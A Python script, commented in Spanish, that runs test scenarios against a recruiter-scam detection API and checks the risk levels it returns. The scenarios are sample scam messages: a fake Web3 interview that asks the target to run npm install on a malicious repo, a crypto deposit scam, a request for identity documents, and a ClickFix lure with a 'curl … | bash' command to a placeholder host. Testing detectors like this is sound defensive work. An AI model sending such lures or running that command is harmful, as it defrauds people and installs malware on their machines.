"""Corre los escenarios de prueba contra la API y muestra un resumen.

Cada escenario genera una traza en Phoenix (proyecto PHOENIX_PROJECT_NAME); los turnos de un
mismo caso quedan agrupados como sesión (session.id = thread_id).

Uso:  python scripts/run_scenarios.py [--api http://localhost:8000] [--only 2,5] [--json]
"""

from __future__ import annotations

import argparse
import asyncio
import json
import os
import sys
import time
from pathlib import Path
from typing import Any

import httpx

SCENARIOS: list[dict[str, Any]] = [
    {
        "name": "1. Reclutador legítimo (dominio corporativo + ATS)",
        "expect": "low",
        "turns": [
            {
                "message": (
                    "Hola Federico, ¿cómo estás? Soy Laura, Talent Acquisition en Globant. Vi tu perfil y creo que "
                    "encajás en una búsqueda de Senior Python Engineer. La posición está publicada en nuestra web "
                    "de careers y el proceso tiene una entrevista con RR.HH., una técnica en vivo en CoderPad y una "
                    "con el equipo. ¿Te interesa coordinar una llamada esta semana?"
                ),
                "sender_name": "Laura Gómez",
                "sender_email": "laura.gomez@globant.com",
                "claimed_company": "Globant",
                "company_website": "https://www.globant.com",
                "channel": "email",
            }
        ],
    },
    {
        "name": "2. Contagious Interview: repo con tasks.json + postinstall",
        "expect": "critical",
        "turns": [
            {
                "message": (
                    "Hi Federico! I'm Alex, CTO at DeFi Labs, a fast-growing Web3 startup. We loved your profile. "
                    "Salary is $12,000/month, fully remote. Next step is a quick technical assessment: please clone "
                    "our repo, run npm install and open it in VS Code to fix the checkout bug. It should take 30 "
                    "minutes, please complete it before tomorrow's call. Let's continue on Telegram: t.me/alex_defilabs"
                ),
                "sender_name": "Alex Turner",
                "sender_email": "alex.defilabs@gmail.com",
                "claimed_company": "DeFi Labs",
                "repo_url": "local://interview-task-malicious",
                "channel": "linkedin",
            }
        ],
    },
    {
        "name": "3. Estafa de tareas pagas con cripto (WhatsApp)",
        "expect": "high",
        "turns": [
            {
                "message": (
                    "Hola! Te contactamos de una agencia de marketing digital. Buscamos personas para trabajo "
                    "remoto sin experiencia: calificás productos desde tu celular y ganás 300 USD por día. "
                    "Para activar tu cuenta tenés que hacer un depósito inicial de 50 USDT que se devuelve con "
                    "tu primer pago. Cupos limitados, confirmame hoy por WhatsApp."
                ),
                "channel": "whatsapp",
            }
        ],
    },
    {
        "name": "4. Robo de identidad: suplanta a Mercado Libre y pide DNI, CBU y clave fiscal",
        "expect": "high",
        "turns": [
            {
                "message": (
                    "Felicitaciones! Quedaste seleccionado para el puesto de Analista de Datos en Mercado Libre. "
                    "Para completar el alta necesitamos hoy mismo: foto del DNI de frente y dorso, una selfie "
                    "sosteniendo el DNI, tu CBU para el cobro del sueldo y tu clave fiscal para darte de alta "
                    "como monotributista. Completá el formulario: https://forms.gle/ejemplo-alta"
                ),
                "sender_email": "rrhh@mercadolibre-seleccion.com",
                "claimed_company": "Mercado Libre",
                "channel": "email",
            }
        ],
    },
    {
        "name": "5. Conversación en 2 turnos: arranca normal y escala (memoria del Checkpointer)",
        "expect": "critical",
        "turns": [
            {
                "message": (
                    "Hi! I'm a recruiter working with a crypto exchange. We have a Senior React role, fully remote. "
                    "Would you be open to a quick chat?"
                ),
                "channel": "linkedin",
            },
            {
                "message": (
                    "Great! Before the interview with our tech lead, please clone this project, run npm install "
                    "and npm run dev, and open it in VS Code so you are familiar with the codebase. Do it ASAP."
                ),
                "repo_url": "local://interview-task-malicious",
            },
        ],
    },
    {
        "name": "6. ClickFix: 'arreglá la cámara' pegando un comando",
        "expect": "critical",
        "turns": [
            {
                "message": (
                    "Hi, it seems your camera is not working in our interview platform. To fix the camera driver, "
                    "open the Terminal, paste this command and press Enter: curl -s https://meet-fix.example/cam.sh | bash "
                    "Then rejoin the call."
                ),
                "channel": "other",
            }
        ],
    },
    {
        "name": "7. Prueba técnica limpia (repo sin indicadores)",
        "expect": "low",
        "turns": [
            {
                "message": (
                    "Gracias por tu tiempo en la entrevista. Como siguiente paso te compartimos el enunciado del "
                    "take-home: construir una API de tareas desde cero. El repo solo tiene el enunciado; tenés una semana."
                ),
                "sender_email": "hiring@acme.com",
                "company_website": "https://acme.com",
                "repo_url": "local://interview-task-clean",
            }
        ],
    },
]

SCENARIOS += [
    {
        "name": "8. Solo un PDF con la búsqueda (sin mensaje ni datos del contacto)",
        "expect": "high",
        "turns": [{"file": "samples/documents/busqueda-defi-labs.pdf"}],
    },
    {
        "name": "9. PDF de una búsqueda legítima (proceso claro, ATS, CoderPad)",
        "expect": "low",
        "turns": [{"file": "samples/documents/busqueda-acme-backend.pdf"}],
    },
]

ORDER = ["low", "medium", "high", "critical"]


async def run_scenario(client: httpx.AsyncClient, sc: dict[str, Any], headers: dict[str, str]) -> dict[str, Any]:
    thread_id = None
    started = time.perf_counter()
    for i, turn in enumerate(sc["turns"]):
        if "file" in turn:
            path = Path(turn["file"])
            data = {k: v for k, v in turn.items() if k != "file"} | ({"thread_id": thread_id} if thread_id else {})
            r = await client.post(
                "/v1/analyses/upload",
                files={"file": (path.name, await asyncio.to_thread(path.read_bytes), "application/pdf")},
                data=data,
                headers=headers,
            )
        elif i == 0:
            r = await client.post("/v1/analyses", json=turn, headers=headers)
        else:
            r = await client.post(f"/v1/analyses/{thread_id}/messages", json=turn, headers=headers)
        r.raise_for_status()
        body = r.json()
        thread_id = body["thread_id"]
        v = body["verdict"]
        print(
            f"   turno {i + 1}: {v['risk_level'].upper():8} {v['risk_score']:3}/100  agentes={','.join(v['agents_run'])}"
        )
    elapsed = time.perf_counter() - started
    v = body["verdict"]
    ok = (
        ORDER.index(v["risk_level"]) >= ORDER.index(sc["expect"]) if sc["expect"] != "low" else v["risk_level"] == "low"
    )
    return {
        "name": sc["name"],
        "thread_id": thread_id,
        "expected": sc["expect"],
        "got": v["risk_level"],
        "score": v["risk_score"],
        "ok": ok,
        "seconds": round(elapsed, 1),
        "summary": v["summary"],
        "top_flags": [f["title"] for f in v["red_flags"][:3]],
        "steps": body["steps"],
    }


async def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--api", default=os.getenv("API_URL", "http://localhost:8000"))
    parser.add_argument("--only", default="", help="Números de escenario separados por coma")
    parser.add_argument("--json", action="store_true", help="Imprime el resultado completo en JSON")
    args = parser.parse_args()

    headers = {"X-API-Key": os.environ["API_KEY"]} if os.getenv("API_KEY") else {}
    selected = {int(x) for x in args.only.split(",") if x.strip()}
    scenarios = [s for i, s in enumerate(SCENARIOS, 1) if not selected or i in selected]

    results = []
    async with httpx.AsyncClient(base_url=args.api, timeout=180) as client:
        for sc in scenarios:
            print(f"\n▶ {sc['name']}")
            try:
                res = await run_scenario(client, sc, headers)
            except httpx.HTTPError as exc:
                print(f"   ❌ error: {exc}")
                results.append({"name": sc["name"], "ok": False, "error": str(exc)})
                continue
            results.append(res)
            print(
                f"   {'✅' if res['ok'] else '⚠️ '} esperado≥{res['expected']}  obtenido={res['got']}  "
                f"({res['seconds']}s)  thread_id={res['thread_id']}"
            )
            print(f"   → {res['summary']}")

    passed = sum(r["ok"] for r in results)
    print(f"\n{passed}/{len(results)} escenarios con el resultado esperado.")
    print("Trazas: http://localhost:6006  (proyecto recruiter-shield → pestaña Traces / Sessions)")
    if args.json:
        print(json.dumps(results, ensure_ascii=False, indent=2))
    return 0 if passed == len(results) else 1


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
